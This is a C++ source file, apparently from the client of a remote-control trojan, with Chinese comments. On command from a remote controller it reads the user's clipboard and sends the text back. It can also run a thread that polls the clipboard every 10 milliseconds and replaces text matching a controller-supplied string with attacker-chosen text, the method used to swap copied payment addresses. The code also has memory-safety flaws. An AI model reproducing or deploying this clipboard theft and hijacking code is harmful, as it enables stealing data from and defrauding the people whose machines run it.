#include "pch.h"
#include "CKeyManager.h"
#include <shlobj.h>

CHAR g_Text[1024] =  {0};

CKeyManager::CKeyManager(CClientSocket* ClientObject) : CManager(ClientObject)
{
	BYTE token = TOKEN_CLIP_START;
	//通知打开对话框
	Send(&token, 1);
	m_hWorkThread = NULL;
}

CKeyManager::~CKeyManager()
{
	InterlockedExchange((LPLONG)&m_bIsWorking, false);
	if (m_hWorkThread)
	{
		WaitForSingleObject(m_hWorkThread, INFINITE);
		CloseHandle(m_hWorkThread);
	}

}

void CKeyManager::OnReceive(LPBYTE lpBuffer, UINT nSize)
{
	switch (lpBuffer[0])
	{
	case COMMAND_GETCLIPBOARD:
		SendClipboardData();
		break;
	case COMMAND_SETCLIPBOARD:
		{

			m_bIsWorking = true;
			m_hWorkThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)WorkThread, this, 0, NULL);
		}

		break;
	default:
		break;
	}
}


void CKeyManager::SendClipboardData()
{
	if ( OpenClipboard(NULL) )
	{
		HANDLE hData = GetClipboardData(CF_TEXT);
		char * buffer = (char*)GlobalLock(hData);
		CHAR TempData[1024]={NULL};
		ZeroMemory(TempData,1024);
		strncpy(TempData,buffer,lstrlen(buffer));
		DWORD	dwBytesLength = 1 + strlen(TempData);
		LPBYTE	lpBuffer = (LPBYTE)LocalAlloc(LPTR, dwBytesLength);

		lpBuffer[0] = TOKEN_CLIPBOARD_DATA;
		memcpy(lpBuffer + 1, (LPBYTE)TempData, strlen(TempData));

		Send((LPBYTE)lpBuffer, dwBytesLength);
		LocalFree(lpBuffer);
		GlobalUnlock(hData);
		CloseClipboard();

	}
}

DWORD WINAPI CKeyManager::WorkThread(LPVOID lparam)
{
	CKeyManager *pThis = (CKeyManager *)lparam;
	try // 控制端强制关闭时会出错
	{
		while (pThis->m_bIsWorking)
		{

			pThis->StarSetClipboard();
			Sleep(10);
		}
	}catch(...){};

	return 0;
}


void setClipboardText(const std::string& text) {
	// 打开剪切板
	if (!OpenClipboard(NULL)) {
		return;
	}

	// 清空剪切板
	EmptyClipboard();

	// 分配全局内存并将文本复制到内存中
	HGLOBAL hClipboardData = GlobalAlloc(GMEM_MOVEABLE, text.size() + 1);
	if (hClipboardData != NULL) {
		char* pClipboardData = static_cast<char*>(GlobalLock(hClipboardData));
		memcpy(pClipboardData, text.c_str(), text.size() + 1);
		GlobalUnlock(hClipboardData);

		// 将内存数据放入剪切板
		SetClipboardData(CF_TEXT, hClipboardData);
	}

	// 关闭剪切板
	CloseClipboard();
}


void CKeyManager::StarSetClipboard()
{
	//监视剪切版内容
	TCHAR *Observe = (TCHAR *)GetBuffer(1);
	//需要修改的剪切板内容
	TCHAR *Replace = (TCHAR *)GetBuffer(1 + (lstrlen(Observe) + 1) * sizeof(TCHAR));

	if (!::OpenClipboard(NULL))
		return;
	HGLOBAL GetClipboard = GetClipboardData(CF_TEXT);
	if (GetClipboard == NULL)
	{
		::CloseClipboard();
		return;
	}
	//当前剪切板内容
	char * buffer = (char*)GlobalLock(GetClipboard);
	::GlobalUnlock(GetClipboard);
	::CloseClipboard();

	if (strcmp(buffer,Observe)==0)//判断当前截切版的内容是否与监视的内容一致
	{
		//修改剪切板内容
		setClipboardText(Replace);
	} 

}
